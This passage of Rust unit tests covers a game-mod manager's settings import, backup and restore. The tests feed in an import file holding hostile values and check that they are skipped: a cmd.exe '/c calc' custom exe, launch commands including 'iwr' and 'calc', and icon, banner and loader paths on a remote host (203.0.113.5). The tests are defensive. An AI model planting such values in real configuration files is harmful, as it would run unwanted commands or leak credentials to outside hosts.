        f.settings.insert("extensions.state".into(), r#"{"notes":{"on":true,"path":"C:\\notes"}}"#.into());
        f.settings.insert("linux.runner".into(), "calc".into());
        for k in RISKS { let (g, key) = k.split_once('.').unwrap(); f.settings.insert(k.into(), "1".into());
            match f.games.iter_mut().find(|s| s.id == g) { Some(s) => { s.settings.insert(key.into(), "1".into()); } None => f.games.push(GameSetup { id: g.into(), settings: [(key.to_string(), "1".to_string())].into(), ..Default::default() }) } }
        f.settings.insert("account.gbUser".into(), r#"{"id":1}"#.into());
        f.settings.insert("telemetry.usage".into(), "1".into());
        f.settings.insert("telemetry.crashes".into(), "0".into());
        f.settings.insert("xxmi.root".into(), "//203.0.113.5/s/XXMI".into());
        let (loader, root) = (games::paths(&db, "zzz").unwrap().importer_dir, db.setting("xxmi.root").unwrap());
        let summer = f.profiles.as_mut().unwrap().iter_mut().find(|p| p.name == "Summer").unwrap();
        summer.icon = Some("img:\\\\203.0.113.5\\s\\a.png".into());
        summer.banner = Some("//203.0.113.5/s/b.png".into());

        let done = apply(&db, &f).unwrap();
        let l: Value = serde_json::from_str(&db.setting("zzz.launch").unwrap().unwrap()).unwrap();
        assert_eq!(l["preLaunch"]["command"], "mine.bat", "this PC's command stays");
        assert!(l.get("postLoad").is_none());
        assert_eq!(l["processPriority"], "HIGH", "the rest still imports");
        assert!(games::paths(&db, "pgr").unwrap().game_dir.is_none() && crate::launch::config(&db, "pgr").unwrap().custom_exe.is_none(), "no program from the file");
        crate::launch::note_other_exes(&db);
        assert!(crate::launch::running_in(&[crate::launch::Proc { pid: u32::MAX, name: "planted.exe".into() }]).is_empty(), "nor one that counts as a game");
        assert_eq!(l["args"], "-screen-width 1920", "game arguments import when there's no custom exe");
        assert!(done.skipped_paths.iter().any(|p| p.starts_with("Zenless Zone Zero pre-launch command: ") && p.contains("iwr")), "{:?}", done.skipped_paths);
        assert!(done.skipped_paths.contains(&"Zenless Zone Zero after-load command: calc".to_string()), "{:?}", done.skipped_paths);
        assert!(done.skipped_paths.contains(&"Icon of Summer: \\\\203.0.113.5\\s\\a.png".to_string()), "{:?}", done.skipped_paths);
        assert!(done.skipped_paths.contains(&"Banner of Summer: //203.0.113.5/s/b.png".to_string()), "{:?}", done.skipped_paths);
        for k in RISKS.into_iter().chain(["games.remote", "patches.rules", "patches.state", "extensions.state", "linux.runner", "telemetry.usage", "account.gbUser"]) { assert_eq!(db.setting(k).unwrap(), None, "{k}"); }
        assert_eq!(db.setting("telemetry.crashes").unwrap().as_deref(), Some("0"));
        assert_eq!((games::paths(&db, "zzz").unwrap().importer_dir, db.setting("xxmi.root").unwrap()), (loader, root), "no folder on another computer");
        assert_eq!(done.skipped_paths.iter().filter(|p| p.contains("203.0.113.5")).count(), 4, "{:?}", done.skipped_paths);
        let p = crate::profiles::list(&db, "zzz").unwrap().into_iter().find(|p| p.name == "Summer").unwrap();
        assert_eq!((p.icon, p.banner), (None, None));

        // a custom exe from the file is left out, and so are its arguments
        let cur = serde_json::json!({ "customExe": "D:\\Tools\\mine.exe", "args": "-a" }).to_string();
        let mut s = ImportSummary::default();
        let file = serde_json::json!({ "customExe": "C:\\Windows\\System32\\cmd.exe", "args": "/c calc" }).to_string();
        let v: Value = serde_json::from_str(&clean_launch(&file, Some(&cur), "Zenless Zone Zero", &mut s)).unwrap();
        assert_eq!((v["customExe"].as_str(), v["args"].as_str()), (Some("D:\\Tools\\mine.exe"), Some("-a")));
        assert_eq!(s.skipped_paths, ["Zenless Zone Zero custom exe: C:\\Windows\\System32\\cmd.exe", "Zenless Zone Zero arguments: /c calc"]);
    }

    #[test]
    fn rejects_other_files_and_newer_versions() {
        assert!(parse("{\"hello\":1}").is_err());
        assert!(parse("not json").is_err());
        let newer = serde_json::json!({ "format": FORMAT, "version": VERSION + 1 }).to_string();
        assert!(parse(&newer).unwrap_err().to_string().contains("newer"));
        assert!(parse(&serde_json::json!({ "format": FORMAT, "version": 1 }).to_string()).is_ok());
    }

    #[test]
    fn import_skips_missing_paths_matches_mods_and_undoes() {
        let t = Tmp::new("import");
        let src = setup(&t.0);
        let mut f = export(&src, true, &BTreeMap::new()).unwrap();
        // the file came from another PC: one folder that isn't here, one that is
        let other_game = t.0.join("ZZZ Game");
        std::fs::create_dir_all(&other_game).unwrap();
        std::fs::write(other_game.join("ZenlessZoneZero.exe"), "").unwrap();
        let z = f.games.iter_mut().find(|g| g.id == "zzz").unwrap();
        z.game_dir = Some(s(&other_game));
        z.shown = Some(true);
        f.games.push(GameSetup { id: "gi".into(), importer_dir: Some("Q:\\Nowhere\\GIMI".into()), game_dir: Some(s(&other_game)), ..Default::default() });
        f.settings.insert("xxmi.root".into(), "Q:\\Nowhere\\XXMI".into());
        f.settings.insert("ui.nsfw".into(), "hide".into());
        // a mod renamed by id on this PC is still found by folder; an unknown one is counted
        let summer = f.profiles.as_mut().unwrap().iter_mut().find(|p| p.name == "Summer").unwrap();
        for m in &mut summer.mods { m.id = "0".repeat(32); }
        summer.mods.push(ProfileMod { id: "f".repeat(32), name: "Not here".into(), folder: "Nobody/Not here".into(), enabled: true, vars: vec![] });
        summer.mods[0].vars = vec![VarValue { ini: "mod.ini".into(), var: "swapvar".into(), value: "2".into() }];
        f.profiles.as_mut().unwrap().push(ProfileOut { game: "zzz".into(), name: "Winter".into(), ..Default::default() });

        let db = src; // same PC state, different file
        let before = snapshot(&db, &BTreeMap::from([("gm.scheme".into(), "dark".into())])).unwrap();
        let pv = preview(&db, &f).unwrap();
        assert_eq!(db.setting("ui.nsfw").unwrap().as_deref(), Some("show"), "a preview changes nothing");
        let in_sandbox = crate::sandbox::with_root(&t.0.join("sandbox"), || preview(&db, &f).unwrap());
        assert!(in_sandbox.skipped_paths.contains(&format!("Zenless Zone Zero game folder: {}", s(&other_game))), "a sandbox copy leaves the PC's folders out: {:?}", in_sandbox.skipped_paths);
        assert_eq!(pv.missing_mods, 1);
        assert!(pv.skipped_paths.iter().any(|p| p.contains("Q:\\Nowhere\\GIMI")));
        assert!(pv.skipped_paths.iter().any(|p| p.contains("Q:\\Nowhere\\XXMI")));
        assert!(pv.skipped_paths.contains(&format!("Genshin Impact game folder: {}", s(&other_game))), "a folder without the game: {:?}", pv.skipped_paths);
        assert_eq!(pv.new_profiles, vec!["Winter (ZZZ)".to_string()]);
        assert!(pv.replaced_profiles.iter().any(|p| p.starts_with("Summer")));

        let done = apply(&db, &f).unwrap();
        assert_eq!(done.skipped_paths, pv.skipped_paths);
        assert_eq!(db.setting("ui.nsfw").unwrap().as_deref(), Some("hide"));
        assert_eq!(db.setting("xxmi.root").unwrap(), None);
        assert_eq!(games::paths(&db, "zzz").unwrap().game_dir, Some(s(&other_game)));
        let gi = games::paths(&db, "gi").unwrap();
        assert_eq!((gi.importer_dir, gi.game_dir), (None, None));
        let ps = crate::profiles::list(&db, "zzz").unwrap();
        let summer = ps.iter().find(|p| p.name == "Summer").unwrap();
        let n: i64 = db.conn.query_row("SELECT COUNT(*) FROM profile_mods WHERE profile_id = ?1", [summer.id], |r| r.get(0)).unwrap();
        assert_eq!(n, 2);
        let v: i64 = db.conn.query_row("SELECT COUNT(*) FROM profile_vars WHERE profile_id = ?1", [summer.id], |r| r.get(0)).unwrap();
        assert_eq!(v, 1);
        assert!(ps.iter().any(|p| p.name == "Winter" && !p.active));

        // undo through a backup file puts every table back
        let data = t.0.join("data");
        let path = save_backup(&data, &before).unwrap();
        let back = load_backup(&data, &path).unwrap();
        assert_eq!(back.ui.get("gm.scheme").map(String::as_str), Some("dark"));
        restore(&db, &back).unwrap();
        assert_eq!(db.setting("ui.nsfw").unwrap().as_deref(), Some("show"));
        assert_eq!(games::paths(&db, "zzz").unwrap().game_dir, None);
        assert!(!crate::profiles::list(&db, "zzz").unwrap().iter().any(|p| p.name == "Winter"));
        assert_eq!(snapshot(&db, &before.ui).unwrap().tables, before.tables);
        // and the exe that counts as a game running (Different exe)
        std::fs::write(t.0.join("PGR CN.exe"), b"MZ").unwrap();
        let folder = |d: Option<String>| games::save_paths(&db, "pgr", &games::GamePaths { game_dir: d, ..Default::default() }).unwrap();
        let runs = || crate::launch::running_in(&[crate::launch::Proc { pid: u32::MAX, name: "PGR CN.exe".into() }]);
        folder(Some(s(&t.0.join("PGR CN.exe"))));
        let with_exe = snapshot(&db, &before.ui).unwrap();
        folder(None);
        assert!(runs().is_empty());
        restore(&db, &with_exe).unwrap();
        assert_eq!(runs(), ["pgr"]);
        // a file outside the backups folder is refused
        let stray = t.0.join("stray.json");
        std::fs::write(&stray, serde_json::to_vec(&before).unwrap()).unwrap();
        assert!(load_backup(&data, &stray).is_err());
    }
}
